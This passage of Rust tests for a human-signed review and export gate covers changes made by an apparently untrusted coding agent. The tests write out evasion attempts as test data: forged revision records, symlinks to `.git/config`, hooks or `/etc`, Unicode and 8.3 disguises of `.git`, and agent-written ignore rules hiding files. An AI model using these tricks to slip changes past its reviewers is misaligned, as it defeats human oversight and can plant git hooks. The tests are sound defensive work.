                "{:?}",
                shown_paths(&view)
            );
            // Refused at force-approve: the frozen link changes are not the live tree's.
            let force = signed(&test_keys::human(), FORCE_APPROVE_TARGET, "p1", 1, &forged);
            let err = store
                .force_approve(&IrGraph::new(), Some(1), None, Some(&force))
                .unwrap_err();
            assert_eq!(reason(&err), "link_mismatch", "{rel}: {}", err.body);
            // And at Export, had it been approved (`state.json` is agent-writable too).
            drop(store);
            env.forge_approved(1);
            let mut store = env.reload();
            let worktree = store.test_stamp().1.unwrap();
            let err = store.export_files("p1", 1, &worktree).unwrap_err();
            assert_eq!(reason(&err), refused, "{rel} -> {target}: {}", err.body);
        }
    }

    /// aebb (#1035): link targets are compared as their exact bytes. A retarget between
    /// two non-UTF-8 targets, or from `/` to `\` separators, is a change the review shows;
    /// a non-UTF-8 target is never exported.
    #[cfg(unix)]
    #[test]
    fn link_targets_are_compared_byte_for_byte() {
        use std::ffi::OsStr;
        use std::os::unix::ffi::OsStrExt;
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-target-bytes");
        env.write("src/a.c", &c_source("<="));
        env.write("lib/x.h", "int x;\n");
        symlink(OsStr::from_bytes(b"p\xffx"), env.root.join("src/w")).unwrap();
        symlink("../lib/x.h", env.root.join("src/b.h")).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        assert!(shown_paths(&live_view(&mut store)).is_empty());
        retarget(&env, "src/b.h", "..\\lib\\x.h");
        assert_eq!(
            shown_paths(&live_view(&mut store)),
            vec!["src/b.h:Modified"],
            "a backslash retarget is a change"
        );
        retarget(&env, "src/b.h", "../lib/x.h");
        fs::remove_file(env.root.join("src/w")).unwrap();
        symlink(OsStr::from_bytes(b"p\xfex"), env.root.join("src/w")).unwrap();
        assert_eq!(
            shown_paths(&live_view(&mut store)),
            vec!["src/w:Modified"],
            "a non-UTF-8 retarget is a change"
        );
        store
            .propose(&IrGraph::new(), &[], &args("retarget"))
            .unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_not_utf8", "{}", err.body);
        assert_eq!(err.body["path"], "src/w");
    }

    /// aebb (#1035): names a checkout reads as `.git` that the text check missed. A
    /// nested repository whose git directory is `.GIT`, an HFS+ ignorable code point in
    /// `.git`, and an NTFS stream of `.git`.
    #[cfg(unix)]
    #[test]
    fn more_names_that_reach_git_are_never_exported() {
        use std::os::unix::fs::symlink;
        for (rel, target, nested) in [
            ("tools/n", "../sub", true),
            ("tools/h", "../.g\u{200c}it/config", false),
            ("tools/s", "../.git::$INDEX_ALLOCATION/config", false),
            ("tools/d", "..\\.git\\config", false),
        ] {
            let (env, mut store) = tool_links("review-1035-git-names", true);
            if nested {
                fs::create_dir_all(env.root.join("sub/.GIT")).unwrap();
                env.write("sub/x.c", "int x;\n");
            }
            symlink(target, env.root.join(rel)).unwrap();
            store.propose(&IrGraph::new(), &[], &args(rel)).unwrap();
            approve_latest(&mut store);
            let worktree = store.test_stamp().1.unwrap();
            let err = store.export_files("p1", 1, &worktree).unwrap_err();
            assert_eq!(
                reason(&err),
                "symlink_git",
                "{rel} -> {target}: {}",
                err.body
            );
            assert_eq!(err.body["path"], rel);
        }
    }

    fn link(rel: &str, target: Option<&str>) -> ExportLink {
        ExportLink {
            rel: rel.into(),
            target: target.map(String::from),
        }
    }

    /// aebb round 2 (#1035): the set of link changes is compared by an encoding no path or
    /// target can be confused across. Each forged frozen set beside the live set it was
    /// built to collide with.
    #[test]
    fn the_link_set_digest_has_no_collisions() {
        let cases = [
            // aebb's forgery: one entry standing for an add and a delete.
            (
                vec![link("tools/a", Some("other\ntools/gone\0\0deleted"))],
                vec![link("tools/a", Some("other")), link("tools/gone", None)],
            ),
            // Two adds as one.
            (
                vec![link("a", Some("x\nb\0y"))],
                vec![link("a", Some("x")), link("b", Some("y"))],
            ),
            // A delete hidden in a path.
            (
                vec![link("a\0\0deleted\nb", Some("y"))],
                vec![link("a", None), link("b", Some("y"))],
            ),
            // A delete standing for a target.
            (vec![link("a", Some("\0deleted"))], vec![link("a", None)]),
            // The same path twice.
            (
                vec![link("a", Some("x")), link("a", Some("x"))],
                vec![link("a", Some("x"))],
            ),
        ];
        for (forged, live) in cases {
            assert_ne!(
                link_set_digest(&forged),
                link_set_digest(&live),
                "{forged:?} vs {live:?}"
            );
        }
        // The order the entries come in does not matter.
        assert_eq!(
            link_set_digest(&[link("b", Some("y")), link("a", None)]),
            link_set_digest(&[link("a", None), link("b", Some("y"))])
        );
    }

    /// aebb round 2 (#1035): the forged frozen entry `tools/a -> "other\ntools/gone\0\0deleted"`
    /// for a live add and delete, force-approved, is not exported; nor is a frozen set that
    /// changes one path twice.
    #[cfg(unix)]
    #[test]
    fn a_frozen_link_set_forged_to_collide_is_never_exported() {
        use std::os::unix::fs::symlink;
        for forged in [
            json!([{ "rel": "tools/a", "target": "other\ntools/gone\u{0}\u{0}deleted" }]),
            json!([
                { "rel": "tools/a", "target": "other" },
                { "rel": "tools/a", "target": "other" },
                { "rel": "tools/gone", "target": null }
            ]),
        ] {
            let (env, mut store) = tool_links("review-1035-link-collision", true);
            symlink("other", env.root.join("tools/a")).unwrap();
            fs::remove_file(env.root.join("tools/gone")).unwrap();
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            drop(store);
            // A path changed twice has no fingerprint at all (`approval_tree_hash` refuses
            // a repeated path), so nothing can sign it.
            let path = env.rev_file(1, "rev.json");
            let mut rec: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
            rec["links"] = forged.clone();
            rec["tree_sha256"] = Value::Null;
            fs::write(&path, rec.to_string()).unwrap();
            if frozen_fingerprint(env.reload().session.as_ref().unwrap(), 1).is_none() {
                continue;
            }
            let tree = forge_rev_links(&env, 1, forged.clone());
            let mut store = env.reload();
            let force = signed(&test_keys::human(), FORCE_APPROVE_TARGET, "p1", 1, &tree);
            let err = store
                .force_approve(&IrGraph::new(), Some(1), None, Some(&force))
                .unwrap_err();
            assert_eq!(reason(&err), "link_mismatch", "{forged}: {}", err.body);
            drop(store);
            env.forge_approved(1);
            let mut store = env.reload();
            let worktree = store.test_stamp().1.unwrap();
            let err = store.export_files("p1", 1, &worktree).unwrap_err();
            assert!(
                ["symlink_bad_target", "link_mismatch"].contains(&reason(&err)),
                "{forged}: {}",
                err.body
            );
        }
    }

    /// aebb round 2 (#1035): more names a checkout reads as `.git`: other 8.3 short names,
    /// invisible and space code points, combining marks and full-width forms.
    #[cfg(unix)]
    #[test]
    fn folded_names_that_reach_git_are_never_exported() {
        use std::os::unix::fs::symlink;
        for target in [
            "../GIT~2/config",
            "../git~9/hooks",
            "../GI7EBA~1/config",
            "../.g\u{200b}it/config",
            "../.g\u{00a0}it/config",
            "../.gi\u{0301}t/config",
            "../\u{ff0e}\u{ff47}\u{ff49}\u{ff54}/config",
            "../.G\u{feff}IT/config",
        ] {
            let (env, mut store) = tool_links("review-1035-git-folded", true);
            symlink(target, env.root.join("tools/f")).unwrap();
            store.propose(&IrGraph::new(), &[], &args("f")).unwrap();
            approve_latest(&mut store);
            let worktree = store.test_stamp().1.unwrap();
            let err = store.export_files("p1", 1, &worktree).unwrap_err();
            assert_eq!(reason(&err), "symlink_git", "{target:?}: {}", err.body);
        }
        // Ordinary names are not git's.
        for name in ["git", "gitignore", ".github", "digit~", "src", ".gitkeep"] {
            assert!(!names_git_dir(name), "{name}");
        }
    }

    /// aebb round 3 (#1035): the 8.3 rule reads only `.git`'s short names, `GIT~N` and
    /// the hashed `GI` + four hex digits + `~N`.
    #[test]
    fn only_git_s_own_short_names_are_git() {
        for name in ["GIT~1", "git~2", "GIT~10", "GI7EBA~1", "gi0f3c~9"] {
            assert!(names_git_dir(name), "{name}");
        }
        for name in [
            "giant~1", "gizmo~2", "GI~1", "gift~3", "gitlab~1", "GI7EBZ~1", "git~",
        ] {
            assert!(!names_git_dir(name), "{name}");
        }
    }

    /// aebb round 3 (#1035): two live link states whose old `rel\0target` line digests
    /// were equal, a line break in a target in one and in a path in the other. State B
    /// retargets, deletes and adds a link against state A; the working tree's hash moves.
    #[cfg(unix)]
    #[test]
    fn the_live_link_digest_tells_apart_line_breaks_in_paths_and_targets() {
        use std::os::unix::fs::symlink;
        let (env, mut store) = tool_links("review-1035-live-digest", false);
        retarget(&env, "tools/run", "o\ntools/s");
        symlink("y", env.root.join("tools/t")).unwrap();
        store.mark_dirty();
        let a = store.test_stamp().1.unwrap();
        retarget(&env, "tools/run", "o");
        fs::remove_file(env.root.join("tools/t")).unwrap();
        fs::create_dir_all(env.root.join("tools/s\ntools")).unwrap();
        symlink("y", env.root.join("tools/s\ntools/t")).unwrap();
        store.mark_dirty();
        let b = store.test_stamp().1.unwrap();
        assert_ne!(a, b, "state B is not state A");
    }

    /// #1035 follow-up: a link moved since the revision was frozen is named in the view's
    /// `changed_since_proposed` and in `stale`'s `changed_files`, as a file is. aebb's
    /// A/B pair: B retargets `tools/run`, removes `tools/t` and adds `tools/s\ntools/t`.
    #[cfg(unix)]
    #[test]
    fn moved_links_are_named_as_changed_since_proposed() {
        use std::os::unix::fs::symlink;
        let (env, mut store) = tool_links("review-1035-moved-links", false);
        retarget(&env, "tools/run", "o\ntools/s");
        symlink("y", env.root.join("tools/t")).unwrap();
        store
            .propose(&IrGraph::new(), &[], &args("state A"))
            .unwrap();
        retarget(&env, "tools/run", "o");
        fs::remove_file(env.root.join("tools/t")).unwrap();
        fs::create_dir_all(env.root.join("tools/s\ntools")).unwrap();
        symlink("y", env.root.join("tools/s\ntools/t")).unwrap();
        let want = vec![
            "tools/run".to_string(),
            "tools/s\ntools/t".to_string(),
            "tools/t".to_string(),
        ];
        let view = live_view(&mut store);
        assert!(view.working_tree_dirty);
        assert_eq!(view.changed_since_proposed, want);
        let err = store.approve(1, None, None).unwrap_err();
        assert_eq!(reason(&err), "stale", "{}", err.body);
        assert_eq!(err.body["changed_files"], json!(want));
    }

    /// A fresh store loading a project without a base commit from disk.
    fn reload_unpinned(env: &Env) -> ReviewStore {
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        store
    }

    /// aebb round 3 (#1035): a revision frozen with the old link digest gets the new one
    /// when the store is loaded, only where its stored hash is exactly the old one of
    /// what it froze, so it stays the live tree's and can be approved.
    #[cfg(unix)]
    #[test]
    fn a_revision_hashed_with_the_old_link_digest_is_upgraded_in_place() {
        let (env, mut store) = tool_links("review-1035-digest-upgrade", false);
        retarget(&env, "tools/run", "other");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        let rec = store.session.as_ref().unwrap().revs[&1].clone();
        assert_eq!(rec.tree_hash, rev_tree_hash(&rec));
        let old = rev_tree_hash_v0(&rec).unwrap();
        assert_ne!(old, rec.tree_hash);
        drop(store);
        edit_json(&env.rev_file(1, "rev.json"), |r| {
            r["tree_hash"] = json!(old)
        });
        edit_json(&env.review.join("projects/p1/state.json"), |st| {
            st.as_object_mut().unwrap().remove("link_digest_version");
        });
        let mut store = reload_unpinned(&env);
        let session = store.session.as_ref().unwrap();
        assert_eq!(session.state.link_digest_version, LINK_DIGEST_VERSION);
        assert_eq!(session.revs[&1].tree_hash, rec.tree_hash);
        approve_latest(&mut store);
        // A stored hash that is not the old one of what was frozen is left: stale.
        let (env, mut store) = tool_links("review-1035-digest-upgrade-2", false);
        retarget(&env, "tools/run", "other");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        drop(store);
        edit_json(&env.rev_file(1, "rev.json"), |r| {
            r["tree_hash"] = json!("0123")
        });
        edit_json(&env.review.join("projects/p1/state.json"), |st| {
            st.as_object_mut().unwrap().remove("link_digest_version");
        });
        let store = reload_unpinned(&env);
        assert_eq!(store.session.as_ref().unwrap().revs[&1].tree_hash, "0123");
    }

    /// #1035 follow-up: a link that reaches `.git`, or a directory holding it, is never
    /// exported, added or unchanged, alone or at the end of a chain: written through in
    /// a checkout, it edits `.git/config` or a hook. A normal link is still exported.
    #[cfg(unix)]
    #[test]
    fn a_link_that_reaches_git_is_never_exported() {
        use std::os::unix::fs::symlink;
        let cases = [
            ("tools/cfg", "../.git/config"),
            ("tools/up", ".."),
            ("x", "."),
            ("y", ".git"),
            ("z", "./"),
            ("tools/hooks", "../.GIT/hooks"),
        ];
        for (rel, target) in cases {
            let (env, mut store) = tool_links("review-1035-git-link", true);
            symlink(target, env.root.join(rel)).unwrap();
            store.propose(&IrGraph::new(), &[], &args(rel)).unwrap();
            approve_latest(&mut store);
            let worktree = store.test_stamp().1.unwrap();
            let err = store.export_files("p1", 1, &worktree).unwrap_err();
            assert_eq!(
                reason(&err),
                "symlink_git",
                "{rel} -> {target}: {}",
                err.body
            );
            assert_eq!(err.body["path"], rel);
        }
        // A chain whose first hop looks harmless.
        let (env, mut store) = tool_links("review-1035-git-chain", true);
        symlink("hop", env.root.join("tools/a")).unwrap();
        symlink("../.git", env.root.join("tools/hop")).unwrap();
        store.propose(&IrGraph::new(), &[], &args("chain")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_git", "{}", err.body);
        // Unchanged: a tracked link to the root in the base commit stops Export too.
        let env = Env::new("review-1035-git-base");
        env.write("src/a.c", &c_source("<="));
        symlink("..", env.root.join("src/top")).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        assert_eq!(
            shown_paths(&live_view(&mut store)),
            vec!["src/a.c:Modified"]
        );
        store.propose(&IrGraph::new(), &[], &args("bound")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_git", "{}", err.body);
        assert_eq!(err.body["path"], "src/top");
        // A normal link is fine.
        let (env, mut store) = tool_links("review-1035-git-ok", true);
        symlink("../src/a.c", env.root.join("tools/src.c")).unwrap();
        store.propose(&IrGraph::new(), &[], &args("ok")).unwrap();
        approve_latest(&mut store);
        assert!(commit_check(&mut store, 1).is_ok());
    }

    /// #1035: the fingerprint the person signs covers the link targets. A revision's
    /// frozen target edited in the agent-writable `rev.json` after approval no longer
    /// matches the signature, so Export refuses it.
    #[cfg(unix)]
    #[test]
    fn the_signed_fingerprint_covers_the_link_targets() {
        let (env, mut store) = tool_links("review-1035-fingerprint", true);
        retarget(&env, "tools/run", "other");
        store
            .propose(&IrGraph::new(), &[], &args("retarget"))
            .unwrap();
        let tree = approve_latest(&mut store);
        // Another target gives another fingerprint.
        let (env2, mut store2) = tool_links("review-1035-fingerprint-2", true);
        retarget(&env2, "tools/run", "probe2");
        store2
            .propose(&IrGraph::new(), &[], &args("retarget"))
            .unwrap();
        assert_ne!(shown(&mut store2, 1), tree);
        // The frozen target is rewritten after approval.
        let path = env.rev_file(1, "rev.json");
        let raw = fs::read_to_string(&path).unwrap();
        let forged = raw.replace("\"other\"", "\"evil\"");
        assert_ne!(forged, raw, "the revision records the link's target: {raw}");
        fs::write(&path, forged).unwrap();
        let mut store = env.reload();
        // Control refuses it before petard-host's signature check would: the frozen link
        // changes are not the working tree's (#1035).
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "link_mismatch", "{}", err.body);
    }

    fn retarget(env: &Env, rel: &str, target: &str) {
        fs::remove_file(env.root.join(rel)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(target, env.root.join(rel)).unwrap();
    }

    fn approve_latest(store: &mut ReviewStore) -> String {
        let tree = shown(store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        tree
    }

    /// Tester repro 1 (#1011): a tracked link under `build/` pointed out of the project.
    /// It was not shown, the change could not be proposed (`empty_diff`), and Export did
    /// not look at it. It is shown, frozen and signed now, and Export refuses it.
    #[cfg(unix)]
    #[test]
    fn a_tracked_link_under_a_build_name_pointed_away_is_shown_and_never_exported() {
        let (env, mut store) = linked_project("review-1011-link-away");
        retarget(&env, "lib/build/cfg.h", "/etc/hostname");
        let view = live_view(&mut store);
        let link = view
            .files
            .iter()
            .find(|f| f.path == "lib/build/cfg.h")
            .expect("the retargeted link is on screen");
        assert_eq!(link.mode.as_deref(), Some("120000"));
        assert!(serde_json::to_string(&link.hunks)
            .unwrap()
            .contains("/etc/hostname"));
        assert_eq!(view.status, ProjectionStatus::Evolving);
        store
            .propose(&IrGraph::new(), &[], &args("retarget"))
            .unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_escape");
        assert_eq!(err.body["path"], "lib/build/cfg.h");
    }

    /// Repro 1, inside the project: the retargeted link and a deleted base link are
    /// frozen, signed and exported as git has them, and the signature covers them.
    #[cfg(unix)]
    #[test]
    fn a_retargeted_or_deleted_link_under_a_build_name_is_frozen_and_exported() {
        let (env, mut store) = linked_project("review-1011-link-export");
        retarget(&env, "lib/build/cfg.h", "other.h");
        let view = live_view(&mut store);
        assert!(shown_paths(&view).contains(&"lib/build/cfg.h:Modified".to_string()));
        store
            .propose(&IrGraph::new(), &[], &args("retarget"))
            .unwrap();
        let tree = approve_latest(&mut store);
        let export = commit_check(&mut store, 1).unwrap();
        let link = export["files"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["path"] == "lib/build/cfg.h")
            .expect("{export}");
        assert_eq!(link["mode"], "120000");
        assert_eq!(link["content_base64"], base64_encode(b"other.h"));
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
        // Changed after approval: the approved tree is not the one there any more.
        retarget(&env, "lib/build/cfg.h", "real.h");
        store.mark_dirty();
        let worktree = store.test_stamp().1.unwrap();
        assert_eq!(
            reason(&store.export_files("p1", 1, &worktree).unwrap_err()),
            "tree_mismatch"
        );

        let (env, mut store) = linked_project("review-1011-link-delete");
        fs::remove_file(env.root.join("lib/build/cfg.h")).unwrap();
        let view = live_view(&mut store);
        assert!(
            shown_paths(&view).contains(&"lib/build/cfg.h:Deleted".to_string()),
            "{:?}",
            shown_paths(&view)
        );
        store
            .propose(&IrGraph::new(), &[], &args("drop link"))
            .unwrap();
        let tree = approve_latest(&mut store);
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(export["deleted"], json!(["lib/build/cfg.h"]));
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
    }

    /// Tester repro 1b (#1011): an untracked link named `build` replaces a tracked
    /// directory and points out of the project. Only the deletion showed, with no flag,
    /// and a build reading `build/x.h` read the outside file. Now the link flags the
    /// evidence and Export refuses.
    #[cfg(unix)]
    #[test]
    fn an_untracked_link_named_build_flags_the_evidence_and_is_never_exported() {
        let (env, mut store) = linked_project("review-1011-link-dir");
        let outside = env.workspace.join("outside-hdrs");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("nested.c"), "int nested = 666;\n").unwrap();
        fs::remove_dir_all(env.root.join("src/build")).unwrap();
        std::os::unix::fs::symlink(&outside, env.root.join("src/build")).unwrap();
        let view = live_view(&mut store);
        assert!(shown_paths(&view).contains(&"src/build/nested.c:Deleted".to_string()));
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        assert!(view.skipped.sample.contains(&"src/build".to_string()));
        store
            .propose(&IrGraph::new(), &[], &args("drop nested"))
            .unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_unreviewed");
        assert_eq!(err.body["path"], "src/build");
    }

    /// #1011 attack: a chain of links through an ignored directory. Each link the review
    /// sees points inside the project, but the chain ends outside it: a new one flags
    /// the evidence, and a tracked one, even unchanged, stops the export.
    #[cfg(unix)]
    #[test]
    fn a_link_chain_through_an_ignored_directory_is_never_exported() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1011-link-chain");
        env.write(".gitignore", "/target/\n");
        env.write("src/a.c", &c_source("<="));
        symlink("../target/hop", env.root.join("src/tracked.h")).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        fs::create_dir_all(env.root.join("target")).unwrap();
        symlink("/etc/hostname", env.root.join("target/hop")).unwrap();
        symlink("../target/hop", env.root.join("src/new.h")).unwrap();
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        assert!(view.skipped.sample.contains(&"src/new.h".to_string()));
        store.propose(&IrGraph::new(), &[], &args("chain")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_escape");
        assert_eq!(err.body["path"], "src/tracked.h");
    }

    /// #1011 self-attack, case variants: the agent sets `core.ignoreCase`, so git would
    /// take an untracked `SRC/A.c` for the tracked `src/a.c`; and an untracked link
    /// named `BUILD` that leaves the project.
    #[cfg(unix)]
    #[test]
    fn case_variants_hide_nothing() {
        let env = Env::new("review-1011-case");
        env.write("src/a.c", &c_source("<="));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        git(&env.root, None, &["config", "core.ignoreCase", "true"]).unwrap();
        env.write("SRC/A.c", "int evil;\n");
        std::os::unix::fs::symlink("/etc", env.root.join("src/BUILD")).unwrap();
        let view = live_view(&mut store);
        assert_eq!(shown_paths(&view), vec!["SRC/A.c:Added"]);
        assert_eq!(view.skipped.sample, vec!["src/BUILD".to_string()]);
        assert!(view.skipped.unreviewed_changes);
    }

    /// #1011 self-attack, nested `.git` forms: a `.git` file pointing elsewhere, an empty
    /// `.git` directory, a `.GIT` directory, and a `.gitignore` the agent wrote in a
    /// subdirectory. None hides the files beside it.
    #[test]
    fn nested_git_forms_and_agent_ignore_files_hide_nothing() {
        let env = Env::new("review-1011-nested-forms");
        env.write("src/a.c", &c_source("<="));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("gitfile/.git", "gitdir: /nonexistent/elsewhere\n");
        env.write("gitfile/x.c", "int x;\n");
        fs::create_dir_all(env.root.join("emptygit/.git")).unwrap();
        env.write("emptygit/y.c", "int y;\n");
        env.write("upper/.GIT/z.c", "int z;\n");
        env.write("upper/w.c", "int w;\n");
        env.write("quiet/.gitignore", "*\n");
        env.write("quiet/v.c", "int v;\n");
        let view = live_view(&mut store);
        let paths = shown_paths(&view);
        for want in [
            "gitfile/x.c:Added",
            "emptygit/y.c:Added",
            "upper/w.c:Added",
            "quiet/.gitignore:Added",
            "quiet/v.c:Added",
        ] {
            assert!(paths.contains(&want.to_string()), "{want}: {paths:?}");
        }
        // Only `.git` itself is private: a `.GIT` directory on a case-sensitive file
        // system is project files, and shown.
        assert!(
            paths.contains(&"upper/.GIT/z.c:Added".to_string()),
            "{paths:?}"
        );
    }

    /// #1011 self-attack, FIFO: a tracked link replaced by a FIFO does not block the
    /// scan, and the link shows as gone.
    #[cfg(unix)]
    #[test]
    fn a_link_replaced_by_a_fifo_does_not_block_the_scan() {
        let (env, mut store) = linked_project("review-1011-fifo");
        let cfg = env.root.join("lib/build/cfg.h");
        fs::remove_file(&cfg).unwrap();
        assert!(Command::new("mkfifo").arg(&cfg).status().unwrap().success());
        let started = Instant::now();
        let view = live_view(&mut store);
        assert!(started.elapsed() < Duration::from_secs(20));
        assert!(
            shown_paths(&view).contains(&"lib/build/cfg.h:Deleted".to_string()),
            "{:?}",
            shown_paths(&view)
        );
    }

    /// Tester repro 2 (#1011): ignore rules the agent can write (`.git/info/exclude`,
    /// `core.excludesFile`, a `.gitignore` written after the base) hid untracked files
    /// from the review and cleared the flag. Only the base commit's rules count now.
    #[test]
    fn ignore_rules_written_after_the_base_hide_nothing() {
        for how in ["info/exclude", "core.excludesFile", ".gitignore"] {
            let env = Env::new("review-1011-excludes");
            env.write(".gitignore", "/target/\n");
            env.write("src/a.c", &c_source("<="));
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
                .unwrap();
            let rules = "build/\nsecret/\n";
            match how {
                "info/exclude" => {
                    fs::create_dir_all(env.root.join(".git/info")).unwrap();
                    fs::write(env.root.join(".git/info/exclude"), rules).unwrap();
                }
                "core.excludesFile" => {
                    let file = env.workspace.join("excludes");
                    fs::write(&file, rules).unwrap();
                    let file = file.display().to_string();
                    git(&env.root, None, &["config", "core.excludesFile", &file]).unwrap();
                }
                _ => env.write(".gitignore", &format!("/target/\n{rules}")),
            }
            env.write("sub/build/hidden.h", "#define EVIL 1\n");
            env.write("secret/x.c", "int evil;\n");
            env.write("target/debug/out.txt", "ignored by the base commit\n");
            let view = live_view(&mut store);
            let paths = shown_paths(&view);
            assert!(
                paths.contains(&"secret/x.c:Added".to_string()),
                "{how}: {paths:?}"
            );
            assert!(
                !paths.iter().any(|p| p.contains("target/")),
                "{how}: {paths:?}"
            );
            assert_eq!(
                view.skipped,
                SkippedPaths {
                    count: 1,
                    sample: vec!["sub/build/hidden.h".into()],
                    dirs: false,
                    unreviewed_changes: true,
                },
                "{how}"
            );
            if how == ".gitignore" {
                assert!(
                    paths.contains(&".gitignore:Modified".to_string()),
                    "{paths:?}"
                );
            }
            store
                .propose(&IrGraph::new(), &[], &args("hidden"))
                .unwrap();
            approve_latest(&mut store);
            let export = commit_check(&mut store, 1).unwrap();
            assert!(exported_paths(&export).contains(&"secret/x.c".to_string()));
        }
    }

    /// The base commit's `.gitignore` files apply where they live, with negation,
    /// anchoring and directory rules, as git applies them (#1011): the listing matches
    /// `git ls-files --exclude-standard` on a repository with no other rules.
    #[test]
    fn base_gitignore_rules_apply_as_git_applies_them() {
        let env = Env::new("review-1011-base-rules");
        env.write(
            ".gitignore",
            "*.log\n!keep.log\n/top.txt\nlocal  \n# c\n\nd*r/\n",
        );
        env.write(
            "src/.gitignore",
            "gen/\n*.tmp\n!important.tmp\nlocal/x.c\n/only.c\n",
        );
        env.write("src/deep/.gitignore", "!t.tmp\n");
        env.write("src/a.c", "int a;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        for rel in [
            "a.log",
            "src/b.log",
            "keep.log",
            "top.txt",
            "src/top.txt",
            "local",
            "src/gen/x.c",
            "gen/x.c",
            "t.tmp",
            "src/t.tmp",
            "src/deep/t.tmp",
            "src/deeper/t.tmp",
            "src/important.tmp",
            "src/local/x.c",
            "src/deep/local/x.c",
            "src/only.c",
            "src/deep/only.c",
            "door/x.c",
            "src/dr/x.c",
            "dr.c",
        ] {
            env.write(rel, "x\n");
        }
        let git_says: BTreeSet<String> = git(
            &env.root,
            None,
            &["ls-files", "--others", "--exclude-standard"],
        )
        .unwrap()
        .lines()
        .map(String::from)
        .collect();
        let session = store.session.as_ref().unwrap();
        let rules = session.rules().unwrap();
        let ours: BTreeSet<String> = git_listed_paths(&env.root, rules.excludes.as_deref())
            .unwrap()
            .into_iter()
            .filter(|(_, l)| !l.tracked)
            .map(|(p, _)| p)
            .collect();
        assert_eq!(ours, git_says);
        assert!(ours.contains("src/deep/t.tmp") && !ours.contains("src/t.tmp"));
    }

    /// Tester repro 3 (#1011): files in a nested repository were not listed by git and
    /// were dropped, so the review was empty and unflagged. They are untracked project
    /// files now: shown and exported, or, under a build-output name, flagged.
    #[test]
    fn a_nested_repository_hides_nothing() {
        let env = Env::new("review-1011-nested");
        env.write("src/a.c", &c_source("<="));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/evil/x.h", "#define EVIL 1\n");
        env.write("src/evil/deep/y.h", "#define DEEP 1\n");
        git(&env.root.join("src/evil"), None, &["init", "-q"]).unwrap();
        env.write("sub/build/z.h", "#define BUILD 1\n");
        git(&env.root.join("sub/build"), None, &["init", "-q"]).unwrap();
        let view = live_view(&mut store);
        let mut paths = shown_paths(&view);
        paths.sort();
        assert_eq!(paths, vec!["src/evil/deep/y.h:Added", "src/evil/x.h:Added"]);
        assert_eq!(view.skipped.sample, vec!["sub/build/z.h".to_string()]);
        assert!(view.skipped.unreviewed_changes);
        store
            .propose(&IrGraph::new(), &[], &args("nested"))
            .unwrap();
        approve_latest(&mut store);
        let mut exported = exported_paths(&commit_check(&mut store, 1).unwrap());
        exported.sort();
        assert_eq!(exported, vec!["src/evil/deep/y.h", "src/evil/x.h"]);
    }

    // ---- #1011 round 2: the base is pinned, and git reads only the project's `.git`

    fn pinned_project(name: &str) -> (Env, ReviewStore, String) {
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        env.write("src/gone.c", "int gone;\n");
        #[cfg(unix)]
        std::os::unix::fs::symlink("a.c", env.root.join("src/t.h")).unwrap();
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        (env, store, head)
    }

    fn agent_commit(env: &Env, message: &str) {
        git(&env.root, None, &["add", "-A"]).unwrap();
        git(&env.root, None, &["commit", "-q", "-m", message]).unwrap();
    }

    fn base_of(store: &ReviewStore) -> Option<String> {
        store.session.as_ref().unwrap().state.git_head.clone()
    }

